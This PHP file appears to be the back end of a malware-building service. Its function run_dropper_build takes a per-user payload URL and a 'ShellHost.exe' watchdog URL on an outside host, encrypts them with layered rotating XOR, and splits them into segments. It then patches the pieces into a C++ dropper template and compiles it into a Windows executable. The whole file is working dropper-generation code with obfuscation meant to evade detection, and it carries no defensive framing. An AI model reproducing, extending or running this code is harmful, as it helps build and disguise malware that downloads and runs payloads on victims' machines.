<?php
// src/dropper_engine.php - Dual-Payload Obfuscation Engine

function rmdir_recursive_dropper($dir) {
    if (!is_dir($dir)) return;
    $files = array_diff(scandir($dir), array('.', '..'));
    foreach ($files as $file) {
        (is_dir("$dir/$file")) ? rmdir_recursive_dropper("$dir/$file") : unlink("$dir/$file");
    }
    return rmdir($dir);
}

function rotating_xor_encrypt($data, $layers) {
    $keys = [];
    $current = $data;
    for ($l = 0; $l < $layers; $l++) {
        $key = array_map(function() { return rand(0, 255); }, range(0, 7));
        $keys[] = $key;
        $next = "";
        for ($i = 0; $i < strlen($current); $i++) {
            $k = $key[$i % 8];
            $next .= chr(ord($current[$i]) ^ (($k + $i) & 0xFF));
        }
        $current = $next;
    }
    return ['data' => $current, 'keys' => $keys];
}

function format_cpp_array($data) {
    $bytes = [];
    for ($i = 0; $i < strlen($data); $i++) {
        $bytes[] = "0x" . strtoupper(dechex(ord($data[$i])));
    }
    return "{ " . implode(", ", $bytes) . " }";
}

function format_cpp_keys($keys) {
    $bytes = [];
    foreach ($keys as $key) {
        foreach ($key as $b) {
            $bytes[] = "0x" . strtoupper(dechex($b));
        }
    }
    return "{ " . implode(", ", $bytes) . " }";
}

function run_dropper_build($username, $custom_id, $output_path) {
    $dropper_src = "c:/inetpub/quaxcheck/dropper/qw.cpp";
    $dropper_obj = "c:/inetpub/quaxcheck/dropper/qw.o";
    $temp_root = "c:/inetpub/quaxcheck/tmp";
    
    if (!is_dir($temp_root)) @mkdir($temp_root, 0777, true);
    
    $build_id = "drop_dual_" . $username . "_" . bin2hex(random_bytes(4));
    $build_dir = $temp_root . "/" . $build_id;
    @mkdir($build_dir, 0777, true);
    
    if (!file_exists($dropper_src)) return ['success' => false, 'log' => "Dropper source (qw.cpp) missing"];

    // 1. Prepare Payload URL (User Specific)
    $payload_url = "https://quaxcheck.com.tr/api/d/" . $username . ".exe";
    $p_segments = str_split($payload_url, ceil(strlen($payload_url) / 4)); // Using 4 segments to ensure size
    $layers = 2;
    
    $p_content = "";
    $p_seg_count = count($p_segments);
    foreach ($p_segments as $idx => $seg) {
        $enc = rotating_xor_encrypt($seg, $layers);
        $p_content .= "    static const unsigned char s" . ($idx+1) . "[] = " . format_cpp_array($enc['data']) . ";\n";
        $p_content .= "    static const unsigned char k" . ($idx+1) . "[] = " . format_cpp_keys($enc['keys']) . ";\n";
    }

    // 2. Prepare Watchdog URL (Static)
    $watchdog_url = "https://quaxcheck.com.tr/api/d/ShellHost.exe";
    $w_segments = str_split($watchdog_url, ceil(strlen($watchdog_url) / 2)); // 2 segments for watchdog
    
    $w_content = "";
    foreach ($w_segments as $idx => $seg) {
        $enc = rotating_xor_encrypt($seg, $layers);
        $w_content .= "    static const unsigned char w" . ($idx+1) . "[] = " . format_cpp_array($enc['data']) . ";\n";
        $w_content .= "    static const unsigned char wk" . ($idx+1) . "[] = " . format_cpp_keys($enc['keys']) . ";\n";
    }

    // 3. Patch Source
    $content = file_get_contents($dropper_src);
    
    // Patch Payload
    $p_logic = "    $p_content\n    std::string r = \"\";\n";
    for ($i = 1; $i <= $p_seg_count; $i++) {
        $p_logic .= "    r += get_resource_data(s$i, sizeof(s$i), k$i, $layers);\n";
    }
    $p_logic .= "    return r;";
    $content = preg_replace('/\/\* KY-OBF-PAYLOAD-START \*\/(.*?)\/\* KY-OBF-PAYLOAD-END \*\//s', "/* KY-OBF-PAYLOAD-START */" . $p_logic . "/* KY-OBF-PAYLOAD-END */", $content);
    
    // Patch Watchdog
    $w_logic = "
    $w_content
    std::string r = \"\";
    r += get_resource_data(w1, sizeof(w1), wk1, $layers);
    r += get_resource_data(w2, sizeof(w2), wk2, $layers);
    return r;
    ";
    $content = preg_replace('/\/\* KY-OBF-WATCHDOG-START \*\/(.*?)\/\* KY-OBF-WATCHDOG-END \*\//s', "/* KY-OBF-WATCHDOG-START */" . $w_logic . "/* KY-OBF-WATCHDOG-END */", $content);
    
    file_put_contents($build_dir . "/qw.cpp", $content);

    // 4. Compilation
    $compiler_path = "C:\\msys64\\mingw64\\bin\\g++.exe";
    $mingw_bin = "C:\\msys64\\mingw64\\bin";
    putenv("PATH=" . $mingw_bin . ";" . getenv("PATH"));

    $compilation_log = "";
    $cmd_compile = "cd /d \"$build_dir\" && \"$compiler_path\" -std=c++17 -O2 -c qw.cpp -o local_qw.o 2>&1";
    $out_c = shell_exec($cmd_compile);
    if ($out_c) $compilation_log .= "Compile: $out_c\n";

    if (!file_exists($build_dir . "/local_qw.o")) {
        rmdir_recursive_dropper($build_dir);
        return ['success' => false, 'log' => "Compilation failed: " . $compilation_log];
    }

    $link_cmd = "cd /d \"$build_dir\" && \"$compiler_path\" local_qw.o \"$dropper_obj\" -o \"$output_path\" -static -lwininet -liphlpapi -lws2_32 -ladvapi32 -lcrypt32 -lshlwapi 2>&1";
    $out_l = shell_exec($link_cmd);
    if ($out_l) $compilation_log .= "Link: $out_l\n";

    $success = file_exists($output_path);
    
    if (!$success && strpos($out_l, "multiple definition of `main'") !== false) {
        $link_cmd_retry = "cd /d \"$build_dir\" && \"$compiler_path\" local_qw.o -o \"$output_path\" -static -lwininet -liphlpapi -lws2_32 -ladvapi32 -lcrypt32 -lshlwapi 2>&1";
        shell_exec($link_cmd_retry);
        $success = file_exists($output_path);
    }

    rmdir_recursive_dropper($build_dir);
    return ['success' => $success, 'log' => $compilation_log];
}
